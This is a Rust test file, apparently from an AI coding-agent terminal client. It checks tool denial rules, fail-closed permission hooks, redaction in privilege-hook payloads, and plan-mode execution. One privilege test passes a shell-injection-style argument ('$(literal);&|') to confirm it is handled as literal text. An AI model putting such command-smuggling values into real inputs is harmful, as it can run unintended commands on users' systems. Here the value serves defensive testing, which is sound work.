    set_reasoning_command(&mut state, &config, "");
    assert!(state.reasoning_picker.is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Reasoning unavailable for this unprofiled model")
    );

    let mut empty_profile = config;
    empty_profile
        .model_profiles
        .insert("local/coder".into(), config::ModelProfile::default());
    set_reasoning_command(&mut state, &empty_profile, "");
    assert!(state.reasoning_picker.is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Reasoning unavailable for this model profile")
    );
}

#[test]
fn reasoning_cycle_uses_configured_order_and_model_change_uses_default() {
    let mut config = CaConfig::default();
    config.model_profiles.insert(
        "local/coder".into(),
        config::ModelProfile {
            reasoning_efforts: vec![config::ReasoningEffort::Low, config::ReasoningEffort::High],
            default_reasoning_effort: Some(config::ReasoningEffort::High),
            reasoning_request_format: Some(config::ReasoningRequestFormat::ReasoningEffort),
            reasoning_stream_field: Some("analysis".into()),
            ..config::ModelProfile::default()
        },
    );
    let model = ModelInfo {
        id: "coder".into(),
        provider: "local".into(),
        display_name: "Coder".into(),
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    apply_model_reasoning_default(&mut state, &config, &model);
    state.current_model = Some(model);
    assert_eq!(state.reasoning_effort, Some(config::ReasoningEffort::High));
    cycle_reasoning_effort(&mut state, &config);
    assert_eq!(state.reasoning_effort, Some(config::ReasoningEffort::Low));
    let options = chat_request_options(&config, "local", "coder", state.reasoning_effort);
    assert_eq!(options.reasoning_effort, Some(config::ReasoningEffort::Low));

    let unknown = ModelInfo {
        id: "unknown".into(),
        provider: "local".into(),
        display_name: "Unknown".into(),
    };
    apply_model_reasoning_default(&mut state, &config, &unknown);
    assert_eq!(state.reasoning_effort, None);
    assert_eq!(
        chat_request_options(
            &config,
            "local",
            "unknown",
            Some(config::ReasoningEffort::High)
        ),
        agent::client::ChatRequestOptions::default()
    );
}

#[test]
fn automation_headless_reasoning_keeps_frozen_absence_after_default_drift() {
    let mut config = CaConfig::default();
    config.model_profiles.insert(
        "local/coder".into(),
        config::ModelProfile {
            reasoning_efforts: vec![
                config::ReasoningEffort::None,
                config::ReasoningEffort::High,
                config::ReasoningEffort::XHigh,
            ],
            default_reasoning_effort: Some(config::ReasoningEffort::High),
            reasoning_request_format: Some(config::ReasoningRequestFormat::ReasoningEffort),
            ..config::ModelProfile::default()
        },
    );
    assert_eq!(
        headless_chat_request_options(&config, "local", "coder", None, false)
            .unwrap()
            .reasoning_effort,
        Some(config::ReasoningEffort::High)
    );
    for effort in [
        None,
        Some(config::ReasoningEffort::None),
        Some(config::ReasoningEffort::High),
        Some(config::ReasoningEffort::XHigh),
    ] {
        assert_eq!(
            headless_chat_request_options(&config, "local", "coder", effort, true)
                .unwrap()
                .reasoning_effort,
            effort,
            "frozen automation reasoning must not inherit a later default"
        );
    }
}

#[test]
fn automation_headless_reasoning_refuses_unsupported_frozen_effort_after_reload() {
    let mut config = CaConfig::default();
    config.model_profiles.insert(
        "local/coder".into(),
        config::ModelProfile {
            reasoning_efforts: vec![config::ReasoningEffort::Low],
            default_reasoning_effort: Some(config::ReasoningEffort::Low),
            reasoning_request_format: Some(config::ReasoningRequestFormat::ReasoningEffort),
            ..config::ModelProfile::default()
        },
    );
    assert!(headless_chat_request_options(
        &config,
        "local",
        "coder",
        Some(config::ReasoningEffort::High),
        true,
    )
    .is_err());
    assert_eq!(
        headless_chat_request_options(
            &config,
            "local",
            "coder",
            Some(config::ReasoningEffort::High),
            false,
        )
        .unwrap()
        .reasoning_effort,
        None
    );
}

/// Two identical tool calls denied by a persistent DenyTool rule must
/// each produce their own typed error result.
#[tokio::test]
async fn duplicate_persistent_denial_preserves_error_status() {
    let rules = vec![config::ApprovalRule::DenyTool("write_file".into())];

    let tc_a = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call_1".into(),
        name: "write_file".into(),
        arguments: serde_json::json!({"path":"/tmp/ca-denied-a","content":"no"}).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let tc_b = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call_2".into(),
        name: "write_file".into(),
        arguments: serde_json::json!({"path":"/tmp/ca-denied-b","content":"no"}).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };

    let workspace = workspace::WorkspaceContext::discover("/tmp").unwrap();
    let outcome = execute_pending_tools_async(
        &[tc_a, tc_b],
        &ApprovalMode::RunEverything,
        &workspace,
        30,
        &rules,
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    let results = outcome.results;

    assert_eq!(results.len(), 2, "expected two results for two tool calls");
    assert_eq!(results[0].tool_id, "call_1");
    assert_eq!(results[1].tool_id, "call_2");

    for (i, r) in results.iter().enumerate() {
        assert!(
            r.output.contains("Denied"),
            "result {i} should contain denial text, got: {}",
            r.output
        );
    }

    assert_eq!(
        results[0].status,
        ResolvedToolStatus::Error,
        "first denial should be Error"
    );
    assert_eq!(
        results[1].status,
        ResolvedToolStatus::Error,
        "second denial must also be Error, not Done"
    );

    assert!(outcome.pending.is_empty());
}

#[tokio::test]
async fn privacy_owned_tui_read_retains_receipt_without_task_local_scope() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[tokio::test]
async fn privacy_owned_tui_batch_prepares_and_writes_real_private_source_without_task_local_scope()
{
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[tokio::test]
async fn tool_dispatch_fires_exact_pre_and_matching_post_hook_events() {
    let temp = tempfile::tempdir().unwrap();
    let input_path = temp.path().join("input.txt");
    let log_path = temp.path().join("events.log");
    std::fs::write(&input_path, "hello\n").unwrap();
    let command = format!(
        "printf '%s\\n' \"$CA_HOOK_EVENT\" >> \"{}\"",
        log_path.display()
    );
    let hook = |event: hooks::HookEvent| config::HookConfig {
        event: event.as_str().into(),
        command: command.clone(),
        enabled: true,
        timeout_secs: 5,
        fail_closed: true,
    };
    let runner = hooks::HookRunner::new(
        vec![
            hook(hooks::HookEvent::PreToolUse),
            hook(hooks::HookEvent::PostToolUse),
            hook(hooks::HookEvent::PostToolUseFailure),
        ],
        sandbox::SandboxMode::PolicyOnly,
    );
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();

    let success = execute_tool_dispatch(
        "read_file",
        &serde_json::json!({"path": input_path}),
        &workspace,
        5,
        sandbox::SandboxMode::PolicyOnly,
        false,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &runner,
        Some("safe-session"),
        None,
    )
    .await;
    assert!(success.is_success());

    let failure = execute_tool_dispatch(
        "not_a_tool",
        &serde_json::json!({}),
        &workspace,
        5,
        sandbox::SandboxMode::PolicyOnly,
        false,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &runner,
        Some("safe-session"),
        None,
    )
    .await;
    assert!(!failure.is_success());
    assert_eq!(
        std::fs::read_to_string(log_path).unwrap(),
        "pre_tool_use\npost_tool_use\npre_tool_use\npost_tool_use_failure\n"
    );
}

#[tokio::test]
async fn privilege_hook_payload_contains_only_exact_metadata_and_redacted_result() {
    let temp = tempfile::tempdir().unwrap();
    let log = temp.path().join("privilege-hook.json");
    let command = format!("/usr/bin/tee \"{}\" >/dev/null", log.display());
    let runner = hooks::HookRunner::new(
        vec![config::HookConfig {
            event: hooks::HookEvent::PostToolUseFailure.as_str().into(),
            command,
            enabled: true,
            timeout_secs: 5,
            fail_closed: true,
        }],
        sandbox::SandboxMode::PolicyOnly,
    );
    let invocation = crate::privilege::PreparedPrivilegeInvocation::display_fixture_for_test(
        "/usr/bin/id",
        vec!["space value".into(), "$(literal);&|".into()],
        temp.path().to_str().unwrap(),
        sandbox::SandboxMode::PolicyOnly,
        &"b".repeat(64),
    );
    let execution = crate::agent::registry::ToolExecutionResult::Failure(format!(
        "authentication output: {}",
        crate::privilege::REDACTION_MARKER
    ));
    run_privilege_post_hook(&invocation, &execution, &runner, Some("session-test")).await;

    let payload = std::fs::read_to_string(log).unwrap();
    assert!(payload.contains(crate::privilege::REDACTION_MARKER));
    assert!(payload.contains("/usr/bin/id"));
    assert!(payload.contains("space value"));
    assert!(!payload.contains("correct horse"));
    assert!(!format!("{invocation:?}{execution:?}").contains("correct horse"));
}

#[tokio::test]
async fn pre_tool_denial_prevents_execution_and_matching_post_event() {
    let temp = tempfile::tempdir().unwrap();
    let output_path = temp.path().join("must-not-exist.txt");
    let runner = hooks::HookRunner::new(
        vec![config::HookConfig {
            event: hooks::HookEvent::PreToolUse.as_str().into(),
            command: r#"printf '%s' '{"permission":"deny","user_message":"policy blocked"}'"#
                .into(),
            enabled: true,
            timeout_secs: 5,
            fail_closed: true,
        }],
        sandbox::SandboxMode::PolicyOnly,
    );
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let result = execute_tool_dispatch(
        "write_file",
        &serde_json::json!({"path": output_path, "content": "no"}),
        &workspace,
        5,
        sandbox::SandboxMode::PolicyOnly,
        false,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &runner,
        None,
        None,
    )
    .await;
    assert!(matches!(
        result,
        crate::agent::registry::ToolExecutionResult::Denied(ref reason)
            if reason == "policy blocked"
    ));
    assert!(!output_path.exists());
}

#[test]
fn before_submit_hook_denial_preserves_canonical_history_and_restores_draft() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path());
    let mut state = AppState::default();
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: "existing".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let original_len = state.messages.len();
    let original_content = state.messages[0].content.clone();
    let accepted = apply_before_submit_hook_result(
        &mut state,
        &store,
        hooks::HookBatchResult {
            denied: Some("blocked".into()),
            contexts: Vec::new(),
            fail_closed: false,
        },
        "@file prompt".into(),
        "expanded secret file content".into(),
    );
    assert!(!accepted);
    assert_eq!(state.messages.len(), original_len);
    assert_eq!(state.messages[0].content, original_content);
    assert_eq!(state.input, "@file prompt");
    assert!(!state.hook_blocked);
}

#[test]
fn before_submit_hook_success_appends_exactly_one_expanded_message() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path());
    let mut state = AppState {
        automatic_task_breakdown: false,
        ..AppState::default()
    };
    assert!(apply_before_submit_hook_result(
        &mut state,
        &store,
        hooks::HookBatchResult::default(),
        "@file prompt".into(),
        "expanded file content".into(),
    ));
    assert_eq!(state.messages.len(), 1);
    assert_eq!(state.messages[0].role, Role::User);
    assert_eq!(state.messages[0].content, "expanded file content");
}

#[tokio::test]
async fn stale_hook_lifecycle_result_discards_only_its_captured_owner() {
    let temp = tempfile::tempdir().unwrap();
    let mut state = AppState {
        current_session: Some(session::SessionV4::new(
            "fixture",
            temp.path().to_string_lossy(),
            "fixture",
            "fixture",
            Vec::new(),
        )),
        active_agent_turn_id: Some(uuid::Uuid::new_v4()),
        stream_generation: 7,
        ..Default::default()
    };
    let current = interactive_hook_owner(&state);
    let runner = hooks::HookRunner::new(
        vec![config::HookConfig {
            event: "after_agent_response".into(),
            command: r#"printf '%s' '{"additional_context":"owner-isolated"}'"#.into(),
            enabled: true,
            timeout_secs: 5,
            fail_closed: true,
        }],
        sandbox::SandboxMode::PolicyOnly,
    );
    let payload = hooks::HookPayload {
        hook_event_name: hooks::HookEvent::AfterAgentResponse.as_str().into(),
        session_id: None,
        cwd: temp.path().to_string_lossy().into(),
        extra: serde_json::json!({}),
    };
    for stale in [
        hooks::HookOwner {
            session_id: Some(uuid::Uuid::new_v4()),
            ..current
        },
        hooks::HookOwner {
            pane_id: current.pane_id.saturating_add(1),
            ..current
        },
        hooks::HookOwner {
            turn_id: Some(uuid::Uuid::new_v4()),
            ..current
        },
        hooks::HookOwner {
            generation: current.generation + 1,
            ..current
        },
        hooks::HookOwner {
            child_id: Some(uuid::Uuid::new_v4()),
            ..current
        },
    ] {
        let old_invocation = hooks::HookInvocation::new(stale);
        let old_runner = runner.for_invocation(old_invocation);
        let current_runner = bind_hook_lifecycle(&mut state, &runner, 3);
        old_runner
            .run_event(
                &stale,
                hooks::HookEvent::AfterAgentResponse,
                &payload,
                &[temp.path().to_path_buf()],
            )
            .await;
        current_runner
            .run_event(
                &current,
                hooks::HookEvent::AfterAgentResponse,
                &payload,
                &[temp.path().to_path_buf()],
            )
            .await;
        let result = HookLifecycleResult {
            generation: 3,
            owner: stale,
            invocation_id: old_invocation.id,
            stage: HookLifecycleStage::SessionStart,
            batch: Default::default(),
        };
        assert!(!hook_lifecycle_matches(&state, &runner, &result));
        assert!(old_runner.take_contexts(&stale).is_empty());
        assert_eq!(current_runner.take_contexts(&current), ["owner-isolated"]);
    }
    let old_invocation = hooks::HookInvocation::new(current);
    let old_runner = runner.for_invocation(old_invocation);
    let current_runner = bind_hook_lifecycle(&mut state, &runner, 8);
    old_runner
        .run_event(
            &current,
            hooks::HookEvent::AfterAgentResponse,
            &payload,
            &[temp.path().to_path_buf()],
        )
        .await;
    current_runner
        .run_event(
            &current,
            hooks::HookEvent::AfterAgentResponse,
            &payload,
            &[temp.path().to_path_buf()],
        )
        .await;
    let late = HookLifecycleResult {
        generation: 7,
        owner: current,
        invocation_id: old_invocation.id,
        stage: HookLifecycleStage::Revalidate {
            event: hooks::HookEvent::AfterAgentResponse,
        },
        batch: Default::default(),
    };
    assert!(!hook_lifecycle_matches(&state, &runner, &late));
    assert_eq!(current_runner.take_contexts(&current), ["owner-isolated"]);
    let matching = HookLifecycleResult {
        generation: 8,
        owner: current,
        invocation_id: current_runner.invocation_id().unwrap(),
        stage: HookLifecycleStage::SessionStart,
        batch: Default::default(),
    };
    assert!(hook_lifecycle_matches(&state, &runner, &matching));
    let mut other_pane = AppState {
        pane_id: panes::PaneId::from(2),
        ..Default::default()
    };
    let other_runner = bind_hook_lifecycle(&mut other_pane, &runner, 9);
    assert!(
        hook_lifecycle_matches(&state, &runner, &matching),
        "newer lifecycle in another pane must not stale this pane"
    );
    let other_result = HookLifecycleResult {
        generation: 9,
        owner: other_runner.owner(),
        invocation_id: other_runner.invocation_id().unwrap(),
        stage: HookLifecycleStage::SessionStart,
        batch: Default::default(),
    };
    assert!(hook_lifecycle_matches(&other_pane, &runner, &other_result));
}

#[tokio::test]
async fn cancelling_lifecycle_in_one_pane_keeps_other_panes_task_alive() {
    let mut left = AppState::default();
    let mut right = AppState {
        pane_id: panes::PaneId::from(2),
        ..Default::default()
    };
    let left_task = tokio::spawn(std::future::pending::<()>());
    let right_task = tokio::spawn(std::future::pending::<()>());
    left.active_hook_abort = Some(left_task.abort_handle());
    right.active_hook_abort = Some(right_task.abort_handle());
    let mut shared = Some(right_task);
    release_owned_hook_task(&mut left, &mut shared, true);
    assert!(
        tokio::time::timeout(std::time::Duration::from_secs(1), left_task)
            .await
            .unwrap()
            .unwrap_err()
            .is_cancelled()
    );
    assert!(shared.is_some());
    assert!(!right.active_hook_abort.as_ref().unwrap().is_finished());
    release_owned_hook_task(&mut right, &mut shared, true);
    assert!(shared.is_none());
}

#[tokio::test]
async fn interrupting_active_turn_retires_owned_response_hook_and_keeps_draft() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path());
    let runner = hooks::HookRunner::new(Vec::new(), sandbox::SandboxMode::PolicyOnly);
    let mut left = AppState {
        input: "replacement draft".into(),
        stream_generation: 7,
        active_agent_turn_id: Some(uuid::Uuid::new_v4()),
        hook_runner: Some(runner.clone()),
        ..Default::default()
    };
    left.turn_lifecycle.begin();
    let owned = bind_hook_lifecycle(&mut left, &runner, 3);
    let mut left_task = tokio::spawn(std::future::pending::<()>());
    left.active_hook_abort = Some(left_task.abort_handle());
    left.hook_running = true;
    let late_result = HookLifecycleResult {
        generation: 3,
        owner: owned.owner(),
        invocation_id: owned.invocation_id().unwrap(),
        stage: HookLifecycleStage::AfterResponse {
            has_tools: false,
            blocked_event: None,
        },
        batch: Default::default(),
    };
    let mut right = AppState {
        pane_id: panes::PaneId::from(2),
        hook_runner: Some(runner.clone()),
        ..Default::default()
    };
    let right_owned = bind_hook_lifecycle(&mut right, &runner, 4);
    let right_task = tokio::spawn(std::future::pending::<()>());
    right.active_hook_abort = Some(right_task.abort_handle());
    right.hook_running = true;
    let mut stream = None;
    let mut tools = None;
    let mut approval = None;
    let mut goal = None;
    stop_active_turn(
        &mut left,
        &store,
        TurnTaskHandles {
            stream: &mut stream,
            tools: &mut tools,
            approval: &mut approval,
            goal: &mut goal,
        },
    );
    let late_matches = hook_lifecycle_matches(&left, &runner, &late_result);
    let cancelled = tokio::time::timeout(std::time::Duration::from_secs(1), &mut left_task).await;
    let task_cancelled = matches!(&cancelled, Ok(Err(error)) if error.is_cancelled());
    if cancelled.is_err() {
        left_task.abort();
        let _ = left_task.await;
    }
    let other_task_alive = !right.active_hook_abort.as_ref().unwrap().is_finished();
    right_task.abort();
    let _ = right_task.await;

    assert!(
        !left.hook_running,
        "retired response hook must not block Enter"
    );
    assert!(left.active_hook_abort.is_none());
    assert!(left.active_hook_lifecycle.is_none());
    assert!(
        task_cancelled,
        "the retired pane-owned hook must be aborted"
    );
    assert!(!late_matches, "cancelled hook result must stay stale");
    assert!(!left.turn_lifecycle.is_active());
    assert_eq!(left.input, "replacement draft");
    assert!(other_task_alive);
    assert!(right.hook_running);
    assert_eq!(
        right.active_hook_lifecycle.unwrap().1,
        hooks::HookInvocation {
            owner: right_owned.owner(),
            id: right_owned.invocation_id().unwrap(),
        }
    );
}

#[test]
fn interrupting_active_turn_preserves_fail_closed_hook_denial() {
    let mut state = AppState {
        hook_blocked: true,
        hook_blocked_event: Some(hooks::HookEvent::PostToolUse),
        ..Default::default()
    };
    state.turn_lifecycle.begin();
    let mut stream = None;
    let mut tools = None;
    let mut approval = None;
    let mut goal = None;
    interrupt_active_turn(
        &mut state,
        TurnTaskHandles {
            stream: &mut stream,
            tools: &mut tools,
            approval: &mut approval,
            goal: &mut goal,
        },
    );
    assert!(state.hook_blocked);
    assert_eq!(
        state.hook_blocked_event,
        Some(hooks::HookEvent::PostToolUse)
    );
}

#[test]
fn fail_closed_session_start_blocks_but_leaves_hooks_repair_path_available() {
    let mut state = AppState::default();
    apply_session_start_hook_result(
        &mut state,
        hooks::HookBatchResult {
            denied: Some("Hook failed (fail-closed)".into()),
            contexts: Vec::new(),
            fail_closed: true,
        },
    );
    if state.hook_blocked {
        open_hook_manager(&mut state, String::new());
    }
    assert!(state.hook_blocked);
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("Run /hooks"));
    assert!(any_overlay_open(&state));
    assert!(state.hook_manager.is_some());
}

#[test]
fn fail_closed_tool_hook_blocks_continuation_and_opens_repair_manager() {
    let mut state = AppState::default();
    state.turn_lifecycle.begin();
    state.active_turn_start_message_count = Some(3);
    state.goal_state = Some(
        goal::GoalState::start(
            "finish the recorded task".into(),
            goal::GoalLimits::from_config(goal::GoalConfig::default()).unwrap(),
            chrono::Utc::now(),
        )
        .unwrap(),
    );
    assert!(apply_tool_hook_block(
        &mut state,
        hooks::HookEvent::PostToolUse,
        "Hook failed (fail-closed)".into(),
    ));
    assert!(state.hook_blocked);
    assert_eq!(
        state.hook_blocked_event,
        Some(hooks::HookEvent::PostToolUse)
    );
    assert!(state.hook_manager.is_some());
    assert!(matches!(
        state.hook_manager_request,
        Some(crate::app::HookManagerRequest {
            operation: crate::app::HookManagerOperation::Reload,
            ..
        })
    ));
    assert_eq!(state.turn_lifecycle.outcome, activity::TurnOutcome::Failed);
    assert_eq!(state.retry_boundary, Some(RetryBoundary::replay(3)));
    assert_eq!(
        state.goal_state.as_ref().map(|goal| goal.status),
        Some(goal::GoalStatus::Paused)
    );
}

#[test]
fn blocked_hook_requires_successful_exact_event_revalidation() {
    let mut state = AppState {
        hook_blocked: true,
        hook_blocked_event: Some(hooks::HookEvent::PostToolUse),
        ..AppState::default()
    };
    assert!(!apply_hook_revalidation_result(
        &mut state,
        hooks::HookEvent::PostToolUse,
        hooks::HookBatchResult {
            denied: Some("still failing".into()),
            contexts: Vec::new(),
            fail_closed: true,
        },
    ));
    assert!(state.hook_blocked);
    assert_eq!(
        state.hook_blocked_event,
        Some(hooks::HookEvent::PostToolUse)
    );
    assert!(apply_hook_revalidation_result(
        &mut state,
        hooks::HookEvent::PostToolUse,
        hooks::HookBatchResult::default(),
    ));
    assert!(!state.hook_blocked);
    assert!(state.hook_blocked_event.is_none());
}

#[tokio::test]
async fn typed_plan_tool_applies_once_without_granting_user_approval() {
    let workspace = workspace::WorkspaceContext::discover("/tmp").unwrap();
    let work_state = test_work_state();
    let mut normalizer =
        agent::dsml::DsmlStreamNormalizer::new(Some(config::ToolCallFormat::DeepseekDsml));
    let payload = concat!(
        "<|DSML|tool_calls>",
        "<|DSML|invoke name=\"propose_plan\">",
        "<|DSML|parameter name=\"expected_revision\" string=\"false\">0</|DSML|parameter>",
        "<|DSML|parameter name=\"title\" string=\"true\">Implement</|DSML|parameter>",
        "<|DSML|parameter name=\"tasks\" string=\"false\">[\"Validate\"]</|DSML|parameter>",
        "</|DSML|invoke>",
        "</|DSML|tool_calls>",
    );
    assert!(normalizer
        .normalize(agent::stream::ProviderEvent::Text(payload.into()))
        .unwrap()
        .is_empty());
    let mut events = normalizer
        .normalize(agent::stream::ProviderEvent::Finish {
            reason: agent::stream::FinishReason::Stop,
            usage: None,
        })
        .unwrap();
    events.extend(
        normalizer
            .normalize(agent::stream::ProviderEvent::Done)
            .unwrap(),
    );
    let mut assembler = agent::stream::AssistantTurnAssembler::new();
    for event in &events {
        assembler.push(event).unwrap();
    }
    let turn = assembler.finish().unwrap();
    assert!(turn.content.is_empty());
    assert_eq!(turn.tool_calls.len(), 1);
    let assembled = &turn.tool_calls[0];
    let call = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: assembled.arguments_retrieved_spans.clone(),
        id: assembled.id.clone(),
        name: assembled.name.clone(),
        arguments: assembled.arguments.clone(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let outcome = execute_pending_tools_async(
        &[call],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &work_state,
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;

    assert_eq!(outcome.results[0].status, ResolvedToolStatus::Done);
    let work = work_state.lock().unwrap();
    let plan = work.plan.as_ref().unwrap();
    assert_eq!(plan.revision, 1);
    assert_eq!(plan.status, work::PlanStatus::Proposed);
    assert!(plan.approved_by.is_none());
}

#[test]
fn plan_approval_ends_the_planning_request_epoch() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.mode = AgentMode::Plan;
    ensure_typed_plan_proposal(&state.work_state, "Plan\n- Test it");
    state.turn_lifecycle.begin();
    state
        .turn_lifecycle
        .set_phase(activity::ActivityPhase::Interaction);
    manage_plan_command(&mut state, "approve");
    assert!(!state.turn_lifecycle.is_active());
    assert!(state.active_turn_prompt.is_none());
}

#[tokio::test]
async fn plan_execute_rebuilds_request_tools_and_successfully_edits_with_empty_graph_grants() {
    let temp = tempfile::tempdir().unwrap();
    let root = temp.path().canonicalize().unwrap();
    let call_arguments =
        serde_json::json!({"path":"plan-proof.txt","content":"executed by current agent\n"});
    let event = serde_json::json!({"choices":[{"index":0,"delta":{"tool_calls":[{
            "index":0,"id":"plan-write","type":"function","function":{
                "name":"write_file","arguments":call_arguments.to_string()
            }
        }]},"finish_reason":"tool_calls"}]});
    let response = format!("data: {event}\n\ndata: [DONE]\n\n").into_bytes();
    let (base_url, captured) = test_provider_sequence(vec![("200 OK", response)]).await;
    let mut config = CaConfig::default_config();
    config.defaults.provider = "local".into();
    config.defaults.model = "plan-model".into();
    config.providers = HashMap::from([(
        "local".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url,
            api_key: String::new(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: config::PromptCacheMode::Implicit,
            models: vec!["plan-model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    let sessions = session::SessionStore::new(root.join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = root.display().to_string();
    state.workspace = workspace::WorkspaceContext::from_primary(root.clone(), root.clone());
    state.skills = test_skill_registry();
    state.mode = AgentMode::Plan;
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "plan-model".into(),
        display_name: "plan-model".into(),
    });
    state.work_state = configured_test_graph(None).0;
    {
        let mut work = state.work_state.lock().unwrap();
        work.user_pause_agent_graph().unwrap();
        let revision = work.revision();
        work.apply_model_mutation(work::WorkMutation::Edit {
            expected_revision: revision,
            title: None,
            body: Some("Write plan-proof.txt and verify its contents.".into()),
            decisions: Vec::new(),
        })
        .unwrap();
        for task in &mut work.plan.as_mut().unwrap().tasks {
            let grant = &mut task.agent.as_mut().unwrap().grant;
            grant.tools.clear();
            grant.paths.clear();
            grant.commands.clear();
        }
    }
    state.turn_lifecycle.begin();
    state.plan_turn_start_revision = Some(0);
    state.active_turn_prompt = Some(crate::app::ActiveTurnPromptState {
        stable_system: "STALE PLANNING EPOCH".into(),
        logical_turn_system: "You are in PLAN mode. Do not execute filesystem tools.".into(),
        logical_turn_retrieved_spans: Vec::new(),
        skill_prompt: String::new(),
        transient_user_prompts: Vec::new(),
        pasted_images: Vec::new(),
        canonical_tools: Some(
            agent::registry::ToolRegistry::builtins()
                .definitions(agent::registry::ToolProfile::Plan),
        ),
    });
    plan::finish_response(&mut state);
    assert!(state.plan_proposal.is_some());
    assert!(!state.turn_lifecycle.is_active());
    assert!(state.active_turn_prompt.is_none());
    manage_plan_command(&mut state, "execute");
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    plan::start_requested(&mut state, &config, &sessions, &tx, &mut handle);
    assert_eq!(state.mode, AgentMode::Agent);
    assert!(state.turn_lifecycle.is_active());
    assert!(plan::manage_command(&mut state, "execute").is_err());
    handle.take().expect("execution starts").await.unwrap();
    while let Ok(event) = rx.try_recv() {
        match event {
            StreamMsg::PromptToolsPrepared { tools, .. } => {
                state.active_turn_prompt.as_mut().unwrap().canonical_tools = Some(tools)
            }
            StreamMsg::ContextPrepared(breakdown, names, _) => {
                state.context_breakdown = Some(breakdown);
                state.active_tool_names = names.into_iter().collect();
            }
            StreamMsg::Delta(delta, _) => handle_stream_delta(&mut state, delta),
            StreamMsg::Error { error, .. } => panic!("unexpected provider failure: {error:?}"),
            _ => {}
        }
    }
    assert!(state.active_tool_names.contains("write_file"));
    assert!(state.active_tool_names.contains("run_command"));
    assert!(!state.active_tool_names.contains("propose_plan"));
    let streaming = state.streaming.take().unwrap();
    let (calls, recovered) =
        finalize_streamed_tool_calls(streaming.tool_calls, &state.active_tool_names, false)
            .unwrap();
    assert!(!recovered);
    let result = execute_pending_tools_async_with_email(
        &calls,
        &ApprovalMode::RunEverything,
        &state.workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        state.job_owner,
        &state.skills,
        &state.work_state,
        None,
        None,
        None,
        None,
        false,
        &test_hook_runner(),
        None,
        None,
        &[],
    )
    .await;
    assert!(result.pending.is_empty());
    assert_eq!(
        result.results[0].status,
        crate::app::ResolvedToolStatus::Done
    );
    assert_eq!(
        std::fs::read_to_string(root.join("plan-proof.txt")).unwrap(),
        "executed by current agent\n"
    );
    let requests = captured.await.unwrap();
    assert_eq!(requests.len(), 1);
    let request = String::from_utf8_lossy(&requests[0]);
    assert!(!request.contains("STALE PLANNING EPOCH"));
    assert!(!request.contains("You are in PLAN mode."));
